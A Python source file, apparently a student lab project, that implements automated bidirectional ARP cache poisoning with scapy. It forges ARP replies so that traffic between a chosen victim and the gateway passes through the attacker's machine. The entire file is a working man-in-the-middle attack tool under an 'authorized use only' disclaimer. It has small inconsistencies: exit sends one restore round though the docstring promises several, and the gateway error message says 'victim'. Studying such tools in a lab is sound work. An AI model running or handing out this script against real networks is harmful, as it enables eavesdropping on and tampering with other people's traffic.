"""
arp_poisoning.py -- Automated bidirectional ARP cache poisoning (man in the middle -- MITM).

2IC80 Lab on Offensive Computer Security -- Final project

**AUTHORIZED USE ONLY**. Run this only on a network you own or are explicitly
permitted to test.

The script forges ARP replies so that a victim host and the gateway both believe the attacker
owns the other's IP address. With OS-level IP forwarding enabled on the attacker, every packet
between the victim and the gateway go through the attacker machine, while the victim keeps its
connectivity. The result can be observed in Wireshark or in the victim ARP cache table.

    Attacker: the machine runs this script
    Victim  : --victim <IP> 
    Gateway : --gateway <IP> (the router / default gateway)

Every --interval <seconds>, it sends:
    to the victim : "gateway_ip is at attacker_mac"
    to the gateway: "victim_ip is at attacker_mac"

On Ctrl+C, the script sends the TRUE mappings several times to heal both ARP caches so the victim
is not left offline.

NOTE: The script might poison the attacker's ARP cache. Hence, it is recommended to set the
MAC of the gateway_ip and the attacker_ip static in the attacker's ARP cache. 
"""


import argparse
import sys
import time

try:
    from scapy.all import (
        ARP,
        Ether,
        conf,
        get_if_hwaddr,
        sendp,
        srp,
    )
except ImportError:
    sys.exit("scapy is not installed. Install it with: pip install scapy")

def resolve_mac(ip, iface, timeout=3, retries=4):
    """Return the MAC address for <IP> by sending ARP who-has requests."""
    for _ in range(retries):
            ans, _ = srp(
                Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                timeout=timeout,
                iface=iface,
                verbose=False,
            )
            for _, reply in ans:
                return reply[ARP].hwsrc
    return None

def poison_once(victim, gateway, attacker_mac, iface):
    """Send one forged ARP reply to the victim and one to the gateway."""
    victim_ip, victim_mac = victim
    gateway_ip, gateway_mac = gateway

    # Tell the victim that the gateway's IP lives at the attacker's MAC.
    sendp(
        Ether(dst=victim_mac)
        / ARP(op=2, psrc=gateway_ip, hwsrc=attacker_mac,
              pdst=victim_ip, hwdst=victim_mac),
        iface=iface,
        verbose=False,
    )
    # Tell the gateway that the victim's IP lives at the attacker's MAC.
    sendp(
        Ether(dst=gateway_mac)
        / ARP(op=2, psrc=victim_ip, hwsrc=attacker_mac,
              pdst=gateway_ip, hwdst=gateway_mac),
        iface=iface,
        verbose=False,
    )

def restore(victim, gateway, iface, rounds=5):
    """Broadcast the TRUE mappings repeatedly to heal both ARP caches."""
    victim_ip, victim_mac = victim
    gateway_ip, gateway_mac = gateway
    print("Restoring ARP caches ...")
    for _ in range(rounds):
        sendp(
            Ether(dst=victim_mac)
            / ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac,
                  pdst=victim_ip, hwdst=victim_mac),
            iface=iface,
            verbose=False,
        )
        sendp(
            Ether(dst=gateway_mac)
            / ARP(op=2, psrc=victim_ip, hwsrc=victim_mac,
                  pdst=gateway_ip, hwdst=gateway_mac),
            iface=iface,
            verbose=False,
        )
        time.sleep(0.2)
    print("The victim and gateway now hold the correct MACs again.")

def parse_args():
    p = argparse.ArgumentParser(
        description="Bidirectional ARP cache poisoning (MITM) for an authorized lab.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("--victim", help="Victim IP address.")
    p.add_argument("--gateway", help="Gateway / router IP address.")
    p.add_argument(
        "--iface",
        default=None,
        help='Interface to use, by its Windows name (e.g. "Wi-Fi" or "Ethernet").'
        "Defaults to scapy's chosen interface. Use --list-ifaces to see names.",
    )
    p.add_argument(
        "--interval",
        type=float,
        default=2.0,
        help="Seconds between re-poison rounds (default: 2).",
    )
    p.add_argument(
        "--restore",
        action="store_true",
        help="Do not poison; just heal the ARP caches of --victim/--gateway and exit.",
    )
    return p.parse_args()

def main():
    args = parse_args()

    if not args.victim or not args.gateway:
        sys.exit("error: --victim and --gateway are required. see --help")

    iface = args.iface or conf.iface

    try:
        attacker_mac = get_if_hwaddr(iface)
    except Exception as e:
        sys.exit(f"error: could not read the MAC of interface {iface}: {e}\n")

    print(f"Interface   : {iface}")
    print(f"Attacker MAC: {attacker_mac}")
    print(f"Resolving victim and gateway MACs (sending ARP requests)...")

    victim_mac = resolve_mac(args.victim, iface)
    gateway_mac = resolve_mac(args.gateway, iface)

    if not victim_mac:
        sys.exit(f"error: no ARP reply from victim {args.victim}."
                 "Check the IP, if the host is up, and using the correct interface")
    if not gateway_mac:
            sys.exit(f"error: no ARP reply from victim {args.gateway}."
                     "Check the IP and using the correct interface")

    victim = (args.victim, victim_mac)
    gateway = (args.gateway, gateway_mac)
    print(f"Victim : {args.victim} - {victim_mac}")
    print(f"Gateway : {args.gateway} - {gateway_mac}")

    if args.restore:
        restore(victim, gateway, iface)
        return 0

    print(f"Poisoning every {args.interval:g}s. Press Ctrl+C to stop and restore.")
    print("    (Make sure IP forwarding is ENABLED so the victim stays online")
    rounds = 0
    try:
        while True:
            poison_once(victim, gateway, attacker_mac, iface)
            rounds += 1
            print(f"\rSent {rounds} poison rounds. "
                  f"victim - gateway via {attacker_mac}", end="", flush = True)
            time.sleep(args.interval)
    except KeyboardInterrupt:
        print("\nStopping...")
        restore(victim, gateway, iface, 1)
    return 0

if __name__ == "__main__":
    main()